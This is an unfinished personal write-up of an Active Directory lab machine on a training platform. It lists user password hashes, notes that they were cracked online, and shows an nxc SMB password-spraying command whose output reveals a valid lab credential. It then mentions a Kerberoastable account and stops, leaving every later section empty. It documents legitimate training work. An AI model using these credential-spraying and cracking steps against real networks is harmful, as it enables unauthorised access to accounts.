# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/7ee340aa-68ab-47da-b529-1590a71df378/take/21---machine-overview
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=
PASS=

## Initial Data

```
id	username	full_name	role		password
1	r.widdleton	Ron Widdleton	Intern Builder	c4a21c4d438819d73d24851e7966229c
2	n.bottomsworth	Neville Bottomsworth Plannner	61ee643c5043eadbcdc6c9d1e3ebd298
3	l.layman	Luna Layman	Planner		8960516f904051176cc5ef67869de88f
4	c.smith		Chen Smith	Builder		bbd151e24516a48790b2cd5845e7f148
5	d.thomas	Dean Thomas	Builder		4d14ff3e264f6a9891aa6cea1cfa17cb
6	s.winnigan	Samuel Winnigan	HR Manager	078576a0569f4e0b758aedf650cb6d9a
7	p.jackson	Parvati Jackson	Shift Lead	eada74b2fa7f5e142ac412d767831b54
8	b.builder	Bob Builder	Electrician	dd4137bab3b52b55f99f18b7cd595448
9	t.ren		Theodore Ren	Safety Officer	bfaf794a81438488e57ee3954c27cd75
10	e.macmillan	Ernest Macmillan Surveyor	47d23284395f618bea1959e710bc68ef
```

### Online crack

![](assets/Pasted%20image%2020261229111321.png)
## Enumeration 

### Valid Credential

```
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/BuildingMagic]
└─$ nxc smb $IP  -u users.txt -p pass.txt          
SMB         10.1.219.178    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:BUILDINGMAGIC.LOCAL) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                     
SMB         10.1.219.178    445    DC01             [+] BUILDINGMAGIC.LOCAL\r.widdleton:lilronron 
SMB         10.1.219.178    445    DC01             [-] Neo4J does not seem to be available on bolt://127.0.0.1:7687.

```


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=r.widdleton
PASS=lilronron


###  Through Bloodhound. There is an account is available for  kerbroasting 
![](assets/Pasted%20image%2020261229112629.png)

### kerbroasting

```


```
## Initial Access 
## Privilege Escalation 
## Post Exploitation 
## Flags 
## Summary 
## References